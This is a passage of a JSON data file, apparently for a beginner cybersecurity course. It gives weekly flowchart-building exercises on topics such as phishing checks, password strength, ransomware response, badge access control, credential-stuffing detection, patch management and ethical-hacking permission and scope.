     "title": "Check the Email (Decision)>>1: Select Email and place it after User.>>2: Connect User → Email: Line Type: Arrow Connection Line>>3: Add text: Email Asks to Click a Link>>4: Select Process/Step and place it after Email.>>5: Connect Email → Process/Step: Line Type: Arrow Connection Line>>6: Add text: Check Sender and Link>>7: Select Decision/Diamond and place it after Process/Step.>>8: Connect Process/Step → Decision/Diamond: Line Type: Arrow Connection Line>>9: Add text: Suspicious?"
    },
    {
     "step": 4,
     "title": "If Suspicious>>1: Select Display/Screen and place it after the decision — this is the YES path.>>2: Connect YES → Display/Screen: Line Type: YES Connection Line>>3: Add text: Do Not Click — Report the Email"
    },
    {
     "step": 5,
     "title": "If Not Suspicious>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Visit the Official Website Directly"
    },
    {
     "step": 6,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → User → Email → Check Sender/Link → Suspicious? → (Report Email) or (Use Official Website) → End"
  },
  "Week4-Flowchart": {
   "toolbox": [
    "Start",
    "End",
    "User",
    "Computer/Laptop",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Weak Passwords: Cybersecurity Decision Algorithm",
   "algorithmIntro": "A user creates a password for a new account on a computer. The system checks whether the password is strong enough. If the password is weak, the user must create a stronger one before continuing. If the password is strong, it is stored securely and the account is protected.",
   "flowchartTitle": "Weak Passwords: Secure Password Decision",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Add the User>>1: Select User and place it after Start.>>2: Connect Start → User: Line Type: Arrow Connection Line>>3: Add text: Create New Account"
    },
    {
     "step": 3,
     "title": "Enter a Password (Decision)>>1: Select Computer/Laptop and place it after User.>>2: Connect User → Computer/Laptop: Line Type: Arrow Connection Line>>3: Add text: Enter Password>>4: Select Decision/Diamond and place it after Computer/Laptop.>>5: Connect Computer/Laptop → Decision/Diamond: Line Type: Arrow Connection Line>>6: Add text: Strong Password?"
    },
    {
     "step": 4,
     "title": "If the Password is WEAK>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Create a Stronger Password"
    },
    {
     "step": 5,
     "title": "If the Password is STRONG>>1: Select Process/Step and place it after the decision — this is the YES path.>>2: Connect YES → Process/Step: Line Type: YES Connection Line>>3: Add text: Store Password Securely"
    },
    {
     "step": 6,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → User → Enter Password → Strong Password? → (Create Stronger Password) or (Store Securely) → End"
  },
  "Week5-Flowchart": {
   "toolbox": [
    "Start",
    "End",
    "User",
    "Phone",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Pretexting: Cybersecurity Decision Algorithm",
   "algorithmIntro": "A user gets a phone call from someone claiming to be an authorized person, asking for confidential information. Before sharing anything, the user must verify the caller's identity using a trusted method. If the identity cannot be verified, the user should not share any information and should report the call. If the identity is verified, the user may share only the information that is truly needed.",
   "flowchartTitle": "Pretexting: Verify Before Sharing",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Add the User>>1: Select User and place it after Start.>>2: Connect Start → User: Line Type: Arrow Connection Line>>3: Add text: Receive Phone Call"
    },
    {
     "step": 3,
     "title": "Verify the Caller (Decision)>>1: Select Phone and place it after User.>>2: Connect User → Phone: Line Type: Arrow Connection Line>>3: Add text: Caller Requests Information>>4: Select Decision/Diamond and place it after Phone.>>5: Connect Phone → Decision/Diamond: Line Type: Arrow Connection Line>>6: Add text: Identity Verified?"
    },
    {
     "step": 4,
     "title": "If NOT Verified>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Do Not Share — Report the Call"
    },
    {
     "step": 5,
     "title": "If Verified>>1: Select Process/Step and place it after the decision — this is the YES path.>>2: Connect YES → Process/Step: Line Type: YES Connection Line>>3: Add text: Share Only Required Information"
    },
    {
     "step": 6,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → User → Phone Call → Identity Verified? → (Report the Call) or (Share Only What's Needed) → End"
  },
  "Week6-Flowchart": {
   "toolbox": [
    "Start",
    "End",
    "Computer/Laptop",
    "Security Monitor",
    "Backup Server",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Ransomware: Cybersecurity Response Algorithm",
   "algorithmIntro": "A user notices files cannot be opened and a ransom message appears on the computer. The system checks whether this looks like a ransomware attack. If it is not ransomware, normal security checks simply continue. If ransomware is suspected, the device is disconnected from the network, the security team is informed, and the system is safely restored from a clean backup.",
   "flowchartTitle": "Ransomware: Secure Response Decision",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Spot the Problem (Decision)>>1: Select Computer/Laptop and place it after Start.>>2: Connect Start → Computer/Laptop: Line Type: Arrow Connection Line>>3: Add text: Files Locked, Ransom Message Appears>>4: Select Decision/Diamond and place it after Computer/Laptop.>>5: Connect Computer/Laptop → Decision/Diamond: Line Type: Arrow Connection Line>>6: Add text: Ransomware Suspected?"
    },
    {
     "step": 3,
     "title": "If NOT Ransomware>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Continue Normal Security Checks"
    },
    {
     "step": 4,
     "title": "If Ransomware is Suspected>>1: Select Process/Step and place it after the decision — this is the YES path.>>2: Connect YES → Process/Step: Line Type: YES Connection Line>>3: Add text: Disconnect Device from Network"
    },
    {
     "step": 5,
     "title": "Report It>>1: Select Security Monitor and place it after Process/Step.>>2: Connect Process/Step → Security Monitor: Line Type: Arrow Connection Line>>3: Add text: Report Incident to Security Team"
    },
    {
     "step": 6,
     "title": "Recover Safely>>1: Select Backup Server and place it after Security Monitor.>>2: Connect Security Monitor → Backup Server: Line Type: Arrow Connection Line>>3: Add text: Restore from Clean Backup"
    },
    {
     "step": 7,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Computer → Ransomware Suspected? → (Continue Checks) or (Disconnect → Report → Restore Backup) → End"
  },
  "Week10-Flowchart": {
   "week": 10,
   "topic": "Access Control",
   "toolbox": [
    "Start",
    "End",
    "Bank Employee",
    "Badge Reader",
    "Role Permission List",
    "Server Room Door",
    "Security Camera",
    "Alarm System",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Access Control: Cybersecurity Algorithm",
   "algorithmIntro": "An employee of Al-Noor Bank arrives at the data-centre door and taps a badge on the Badge Reader. If the badge is not valid, the door stays locked and a message is shown. If the badge is valid, the system checks the employee's role in the Role Permission List. A role that is not allowed in the server room triggers the Alarm System so the guard is told. An allowed role gets the Server Room Door unlocked, and the Security Camera records who went in.",
   "flowchartTitle": "Access Control: Bank Data Centre Entry Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Employee Arrives>>1: Select Bank Employee and place it after Start.>>2: Connect Start → Bank Employee: Line Type: Arrow Connection Line>>3: Add text: Employee Arrives at Server Room"
    },
    {
     "step": 3,
     "title": "Scan the Badge>>1: Select Badge Reader and place it after Bank Employee.>>2: Connect Bank Employee → Badge Reader: Line Type: Arrow Connection Line>>3: Add text: Tap Badge on Reader"
    },
    {
     "step": 4,
     "title": "First Check (Decision)>>1: Select Decision/Diamond and place it after Badge Reader.>>2: Connect Badge Reader → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Badge Valid?"
    },
    {
     "step": 5,
     "title": "If the Badge is NOT Valid>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Access Denied: Door Stays Locked"
    },
    {
     "step": 6,
     "title": "If the Badge is Valid>>1: Select Role Permission List and place it after the decision — this is the YES path.>>2: Connect YES → Role Permission List: Line Type: YES Connection Line>>3: Add text: Check the Role in the Permission List"
    },
    {
     "step": 7,
     "title": "Second Check (Decision)>>1: Select Decision/Diamond and place it after Role Permission List.>>2: Connect Role Permission List → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Role Allowed in Server Room?"
    },
    {
     "step": 8,
     "title": "If the Role is NOT Allowed>>1: Select Alarm System and place it after the decision — this is the NO path.>>2: Connect NO → Alarm System: Line Type: NO Connection Line>>3: Add text: Alert the Security Guard"
    },
    {
     "step": 9,
     "title": "If the Role is Allowed>>1: Select Server Room Door and place it after the decision — this is the YES path.>>2: Connect YES → Server Room Door: Line Type: YES Connection Line>>3: Add text: Unlock the Door for 10 Seconds"
    },
    {
     "step": 10,
     "title": "Record the Entry>>1: Select Security Camera and place it after Server Room Door.>>2: Connect Server Room Door → Security Camera: Line Type: Arrow Connection Line>>3: Add text: Record Who Entered on Camera"
    },
    {
     "step": 11,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Bank Employee → Badge Reader → Badge Valid? → (Door Locked) or (Role Permission List → Role Allowed? → (Alarm System) or (Unlock Door → Camera Records)) → End"
  },
  "Week11-Flowchart": {
   "week": 11,
   "topic": "Active Directory",
   "toolbox": [
    "Start",
    "End",
    "HR Officer",
    "Domain Controller",
    "Security Group",
    "Group Policy Object",
    "Staff Workstation",
    "File Server",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Active Directory: Cybersecurity Algorithm",
   "algorithmIntro": "A school sends a request to create a network account for a new teacher. The IT manager must approve it first. If the request is not approved it is returned to HR. If it is approved, the Domain Controller creates the user in Active Directory, the user is added to the Teachers Security Group, and the Group Policy Object applies the password and screen-lock rules. When the teacher logs in at a Staff Workstation, a wrong password locks the account after five tries. A correct login opens only the shared folders on the File Server that the group is allowed to use.",
   "flowchartTitle": "Active Directory: New Teacher Account Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "HR Sends the Request>>1: Select HR Officer and place it after Start.>>2: Connect Start → HR Officer: Line Type: Arrow Connection Line>>3: Add text: HR Sends New Teacher Request"
    },
    {
     "step": 3,
     "title": "Approval Check (Decision)>>1: Select Decision/Diamond and place it after HR Officer.>>2: Connect HR Officer → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Approved by IT Manager?"
    },
    {
     "step": 4,
     "title": "If NOT Approved>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Request Rejected: Return to HR"
    },
    {
     "step": 5,
     "title": "If Approved>>1: Select Domain Controller and place it after the decision — this is the YES path.>>2: Connect YES → Domain Controller: Line Type: YES Connection Line>>3: Add text: Create the User in Active Directory"
    },
    {
     "step": 6,
     "title": "Add to a Group>>1: Select Security Group and place it after Domain Controller.>>2: Connect Domain Controller → Security Group: Line Type: Arrow Connection Line>>3: Add text: Add User to the Teachers Group"
    },
    {
     "step": 7,
     "title": "Apply the Rules>>1: Select Group Policy Object and place it after Security Group.>>2: Connect Security Group → Group Policy Object: Line Type: Arrow Connection Line>>3: Add text: Apply Password and Screen-Lock Policy"
    },
    {
     "step": 8,
     "title": "First Login (Decision)>>1: Select Staff Workstation and place it after Group Policy Object.>>2: Connect Group Policy Object → Staff Workstation: Line Type: Arrow Connection Line>>3: Add text: Teacher Logs In>>4: Select Decision/Diamond and place it after Staff Workstation.>>5: Connect Staff Workstation → Decision/Diamond: Line Type: Arrow Connection Line>>6: Add text: Password Correct?"
    },
    {
     "step": 9,
     "title": "If the Password is WRONG>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Account Locks After 5 Wrong Tries"
    },
    {
     "step": 10,
     "title": "If the Password is CORRECT>>1: Select File Server and place it after the decision — this is the YES path.>>2: Connect YES → File Server: Line Type: YES Connection Line>>3: Add text: Open Only the Shared Folders of the Group"
    },
    {
     "step": 11,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → HR Officer → Approved? → (Rejected) or (Domain Controller → Security Group → Group Policy → Workstation → Password Correct? → (Locked) or (File Server)) → End"
  },
  "Week12-Flowchart": {
   "week": 12,
   "topic": "Attacking an IAM",
   "toolbox": [
    "Start",
    "End",
    "Attacker",
    "Login Portal",
    "IAM Server",
    "SIEM Monitor",
    "Firewall",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Attacking an IAM: Cybersecurity Response Algorithm",
   "algorithmIntro": "An attacker uses a list of leaked passwords to try thousands of logins on the Login Portal of an online shop. The IAM Server checks every attempt. If there are not too many failures, normal logins are allowed. If there are too many failures, the SIEM Monitor raises a credential-stuffing alert. Then the team checks the account: without MFA the account is locked and a password reset is forced, and with MFA on, the Firewall simply blocks the attacker's IP address.",
   "flowchartTitle": "Attacking an IAM: Credential Stuffing Response Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "The Attack Begins>>1: Select Attacker and place it after Start.>>2: Connect Start → Attacker: Line Type: Arrow Connection Line>>3: Add text: Attacker Uses Leaked Passwords"
    },
    {
     "step": 3,
     "title": "Thousands of Tries>>1: Select Login Portal and place it after Attacker.>>2: Connect Attacker → Login Portal: Line Type: Arrow Connection Line>>3: Add text: Thousands of Login Tries"
    },
    {
     "step": 4,
     "title": "IAM Checks the Logins>>1: Select IAM Server and place it after Login Portal.>>2: Connect Login Portal → IAM Server: Line Type: Arrow Connection Line>>3: Add text: IAM Checks Every Attempt"
    },
    {
     "step": 5,
     "title": "Detect the Attack (Decision)>>1: Select Decision/Diamond and place it after IAM Server.>>2: Connect IAM Server → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Too Many Failed Logins?"
    },
    {
     "step": 6,
     "title": "If NOT Too Many>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Normal Logins Are Allowed"
    },
    {
     "step": 7,
     "title": "If Too Many Failures>>1: Select SIEM Monitor and place it after the decision — this is the YES path.>>2: Connect YES → SIEM Monitor: Line Type: YES Connection Line>>3: Add text: Raise Credential-Stuffing Alert>>4: Select Decision/Diamond and place it after SIEM Monitor.>>5: Connect SIEM Monitor → Decision/Diamond: Line Type: Arrow Connection Line>>6: Add text: MFA Enabled on the Account?"
    },
    {
     "step": 8,
     "title": "If MFA is OFF>>1: Select Process/Step and place it after the decision — this is the NO path.>>2: Connect NO → Process/Step: Line Type: NO Connection Line>>3: Add text: Lock Account and Force Password Reset"
    },
    {
     "step": 9,
     "title": "If MFA is ON>>1: Select Firewall and place it after the decision — this is the YES path.>>2: Connect YES → Firewall: Line Type: YES Connection Line>>3: Add text: Block the Attacker IP Address"
    },
    {
     "step": 10,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Attacker → Login Portal → IAM Server → Too Many Failures? → (Normal Login) or (SIEM Alert → MFA On? → (Lock + Reset) or (Block IP)) → End"
  },
  "Week13-Flowchart": {
   "week": 13,
   "topic": "Assessing and Identifying",
   "toolbox": [
    "Start",
    "End",
    "Security Analyst",
    "Asset List",
    "Vulnerability Scanner",
    "Risk Register",
    "Patch Server",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Assessing and Identifying: Cybersecurity Algorithm",
   "algorithmIntro": "A hotel group wants to find weak points in its Wi-Fi and booking systems. The Security Analyst lists every device in the Asset List and runs the Vulnerability Scanner. If no weakness is found, a report says the systems look healthy. If weaknesses are found, each one is written in the Risk Register and rated. A high-risk weakness (CVSS 7 or more) is sent to the Patch Server to be fixed within 48 hours, while a lower risk waits for the next monthly maintenance.",
   "flowchartTitle": "Assessing and Identifying: Vulnerability Assessment Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Begin the Assessment>>1: Select Security Analyst and place it after Start.>>2: Connect Start → Security Analyst: Line Type: Arrow Connection Line>>3: Add text: Analyst Starts the Assessment"
    },
    {
     "step": 3,
     "title": "Identify the Assets>>1: Select Asset List and place it after Security Analyst.>>2: Connect Security Analyst → Asset List: Line Type: Arrow Connection Line>>3: Add text: List All Devices and Systems"
    },
    {
     "step": 4,
     "title": "Scan for Weaknesses>>1: Select Vulnerability Scanner and place it after Asset List.>>2: Connect Asset List → Vulnerability Scanner: Line Type: Arrow Connection Line>>3: Add text: Scan Every Asset for Weaknesses"
    },
    {
     "step": 5,
     "title": "Scan Result (Decision)>>1: Select Decision/Diamond and place it after Vulnerability Scanner.>>2: Connect Vulnerability Scanner → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Any Weakness Found?"
    },
    {
     "step": 6,
     "title": "If NO Weakness>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Report: Systems Look Healthy"
    },
    {
     "step": 7,
     "title": "If a Weakness is Found>>1: Select Risk Register and place it after the decision — this is the YES path.>>2: Connect YES → Risk Register: Line Type: YES Connection Line>>3: Add text: Record and Rate Each Weakness"
    },
    {
     "step": 8,
     "title": "Rate the Risk (Decision)>>1: Select Decision/Diamond and place it after Risk Register.>>2: Connect Risk Register → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: High Risk (CVSS 7 or More)?"
    },
    {
     "step": 9,
     "title": "If the Risk is LOW>>1: Select Process/Step and place it after the decision — this is the NO path.>>2: Connect NO → Process/Step: Line Type: NO Connection Line>>3: Add text: Fix in the Monthly Maintenance"
    },
    {
     "step": 10,
     "title": "If the Risk is HIGH>>1: Select Patch Server and place it after the decision — this is the YES path.>>2: Connect YES → Patch Server: Line Type: YES Connection Line>>3: Add text: Patch Within 48 Hours"
    },
    {
     "step": 11,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Analyst → Asset List → Scanner → Weakness Found? → (Healthy Report) or (Risk Register → High Risk? → (Monthly Fix) or (Patch in 48 Hours)) → End"
  },
  "Week14-Flowchart": {
   "week": 14,
   "topic": "Vulnerabilities of Systems",
   "toolbox": [
    "Start",
    "End",
    "Security Alert Feed",
    "Web Server",
    "Test Server",
    "Backup Server",
    "Patch Manager",
    "Vulnerability Scanner",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Vulnerabilities of Systems: Cybersecurity Algorithm",
   "algorithmIntro": "A security alert announces a critical weakness in web-server software used by an airline booking site. The team checks the version of its Web Server. If the version is safe, no action is needed. If it is vulnerable, the patch is first tested on a Test Server. A patch that causes errors is rolled back. A patch that works is applied only after the Backup Server saves the live data. The Patch Manager then installs it on the live server and the Vulnerability Scanner re-scans to confirm the weakness is gone.",
   "flowchartTitle": "Vulnerabilities of Systems: Patch Management Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "A Warning Arrives>>1: Select Security Alert Feed and place it after Start.>>2: Connect Start → Security Alert Feed: Line Type: Arrow Connection Line>>3: Add text: New Critical Weakness Announced"
    },
    {
     "step": 3,
     "title": "Check Our System>>1: Select Web Server and place it after Security Alert Feed.>>2: Connect Security Alert Feed → Web Server: Line Type: Arrow Connection Line>>3: Add text: Check the Web Server Version"
    },
    {
     "step": 4,
     "title": "Version Check (Decision)>>1: Select Decision/Diamond and place it after Web Server.>>2: Connect Web Server → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Version is Vulnerable?"
    },
    {
     "step": 5,
     "title": "If the Version is Safe>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: No Action Needed: Version is Safe"
    },
    {
     "step": 6,
     "title": "If the Version is Vulnerable>>1: Select Test Server and place it after the decision — this is the YES path.>>2: Connect YES → Test Server: Line Type: YES Connection Line>>3: Add text: Test the Patch on a Copy First"
    },
    {
     "step": 7,
     "title": "Test Result (Decision)>>1: Select Decision/Diamond and place it after Test Server.>>2: Connect Test Server → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Patch Works With No Errors?"
    },
    {
     "step": 8,
     "title": "If the Patch Fails>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Roll Back and Ask Support for Help"
    },
    {
     "step": 9,
     "title": "If the Patch Works>>1: Select Backup Server and place it after the decision — this is the YES path.>>2: Connect YES → Backup Server: Line Type: YES Connection Line>>3: Add text: Back Up the Live Data"
    },
    {
     "step": 10,
     "title": "Install the Patch>>1: Select Patch Manager and place it after Backup Server.>>2: Connect Backup Server → Patch Manager: Line Type: Arrow Connection Line>>3: Add text: Install the Patch on the Live Server"
    },
    {
     "step": 11,
     "title": "Confirm the Fix>>1: Select Vulnerability Scanner and place it after Patch Manager.>>2: Connect Patch Manager → Vulnerability Scanner: Line Type: Arrow Connection Line>>3: Add text: Re-scan to Confirm It is Fixed"
    },
    {
     "step": 12,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Alert → Web Server → Vulnerable? → (No Action) or (Test Server → Works? → (Roll Back) or (Backup → Patch Manager → Re-scan)) → End"
  },
  "Week15-Flowchart": {
   "week": 15,
   "topic": "Cybersecurity and Ethical Hacking",
   "toolbox": [
    "Start",
    "End",
    "Ethical Hacker",
    "Client Manager",
    "Scope Document",
    "Testing Laptop",
    "Test Log",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Cybersecurity and Ethical Hacking: Cybersecurity Algorithm",
   "algorithmIntro": "An ethical hacker is hired to test a logistics company. Before touching any system the hacker asks the Client Manager for written permission. If there is no signed permission, the test stops because hacking without permission is illegal. If permission is signed, the hacker reads the Scope Document to see which systems are allowed. A target that is out of scope is skipped and confirmed with the client in writing. An in-scope target gets a safe scan from the Testing Laptop, and every action is written in the Test Log.",
   "flowchartTitle": "Ethical Hacking: Permission and Scope Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "The Job Begins>>1: Select Ethical Hacker and place it after Start.>>2: Connect Start → Ethical Hacker: Line Type: Arrow Connection Line>>3: Add text: Tester Receives the Test Job"
    },
    {
     "step": 3,
     "title": "Ask for Permission>>1: Select Client Manager and place it after Ethical Hacker.>>2: Connect Ethical Hacker → Client Manager: Line Type: Arrow Connection Line>>3: Add text: Ask for Written Permission"
    },
    {
     "step": 4,
     "title": "Permission Check (Decision)>>1: Select Decision/Diamond and place it after Client Manager.>>2: Connect Client Manager → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Signed Permission Received?"
    },
    {
     "step": 5,
     "title": "If NO Permission>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: STOP: Testing Without Permission is Illegal"
    },
    {
     "step": 6,
     "title": "If Permission is Signed>>1: Select Scope Document and place it after the decision — this is the YES path.>>2: Connect YES → Scope Document: Line Type: YES Connection Line>>3: Add text: Read Which Systems are Allowed"
    },
    {
     "step": 7,
     "title": "Scope Check (Decision)>>1: Select Decision/Diamond and place it after Scope Document.>>2: Connect Scope Document → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Target System is in Scope?"
    },
    {
     "step": 8,
     "title": "If OUT of Scope>>1: Select Process/Step and place it after the decision — this is the NO path.>>2: Connect NO → Process/Step: Line Type: NO Connection Line>>3: Add text: Skip It and Ask the Client in Writing"
    },
    {
     "step": 9,
     "title": "If IN Scope>>1: Select Testing Laptop and place it after the decision — this is the YES path.>>2: Connect YES → Testing Laptop: Line Type: YES Connection Line>>3: Add text: Run a Safe Scan on the Target"
    },
    {
     "step": 10,
     "title": "Keep a Record>>1: Select Test Log and place it after Testing Laptop.>>2: Connect Testing Laptop → Test Log: Line Type: Arrow Connection Line>>3: Add text: Write Down Every Action and Finding"
    },
    {
     "step": 11,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Ethical Hacker → Client Manager → Permission? → (STOP) or (Scope Document → In Scope? → (Skip) or (Safe Scan → Test Log)) → End"
  },
  "Week16-Flowchart": {
   "week": 16,
   "topic": "Cybersecurity and Ethical Hacking",
   "toolbox": [
    "Start",
    "End",
    "Penetration Tester",
    "Findings Report",
    "IT Manager",
    "Security Engineer",
    "Testing Laptop",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Cybersecurity and Ethical Hacking: Cybersecurity Algorithm",
   "algorithmIntro": "A penetration tester finds that a school's admin account uses a weak password. The tester writes a Findings Report with evidence. If the finding is not critical it is added to the normal fix list. If it is critical, the IT Manager is told at once and the Security Engineer changes the password and turns on MFA. The tester then retests with the Testing Laptop. If the weakness can still be exploited, the finding goes back to the engineer. If it can no longer be exploited, the finding is closed and the report is archived.",
   "flowchartTitle": "Ethical Hacking: Report and Retest Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "A Weakness is Found>>1: Select Penetration Tester and place it after Start.>>2: Connect Start → Penetration Tester: Line Type: Arrow Connection Line>>3: Add text: Tester Finds a Weak Admin Password"
    },
    {
     "step": 3,
     "title": "Write the Report>>1: Select Findings Report and place it after Penetration Tester.>>2: Connect Penetration Tester → Findings Report: Line Type: Arrow Connection Line>>3: Add text: Write the Report With Evidence"
    },
    {
     "step": 4,
     "title": "Severity Check (Decision)>>1: Select Decision/Diamond and place it after Findings Report.>>2: Connect Findings Report → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Is the Finding Critical?"
    },
    {
     "step": 5,
     "title": "If NOT Critical>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Add to the Normal Fix List"
    },
    {
     "step": 6,
     "title": "If Critical>>1: Select IT Manager and place it after the decision — this is the YES path.>>2: Connect YES → IT Manager: Line Type: YES Connection Line>>3: Add text: Tell the IT Manager at Once"
    },
    {
     "step": 7,
     "title": "Fix the Weakness>>1: Select Security Engineer and place it after IT Manager.>>2: Connect IT Manager → Security Engineer: Line Type: Arrow Connection Line>>3: Add text: Change Password and Turn On MFA"
    },
    {
     "step": 8,
     "title": "Retest the Fix>>1: Select Testing Laptop and place it after Security Engineer.>>2: Connect Security Engineer → Testing Laptop: Line Type: Arrow Connection Line>>3: Add text: Retest the Admin Account"
    },
    {
     "step": 9,
     "title": "Retest Result (Decision)>>1: Select Decision/Diamond and place it after Testing Laptop.>>2: Connect Testing Laptop → Decision/Diamond: Line Type: Arrow Connection Line>>3: Add text: Still Exploitable?"
    },
    {
     "step": 10,
     "title": "If Still Exploitable>>1: Select Process/Step and place it after the decision — this is the YES path.>>2: Connect YES → Process/Step: Line Type: YES Connection Line>>3: Add text: Send Back to the Security Engineer"
    },
    {
     "step": 11,
     "title": "If Fixed>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Close the Finding and Archive the Report"
    },
    {
     "step": 12,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Tester → Findings Report → Critical? → (Normal Fix List) or (IT Manager → Engineer → Retest → Still Exploitable? → (Send Back) or (Close + Archive)) → End"
  },
  "Week17-Flowchart": {
   "week": 17,
   "topic": "Public Key Cryptography",
   "toolbox": [
    "Start",
    "End",
    "Sender Laptop",
    "Certificate Authority",
    "AES Key Generator",
    "Public Key Lock",
    "Receiver Private Key",
    "Hash Checker",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
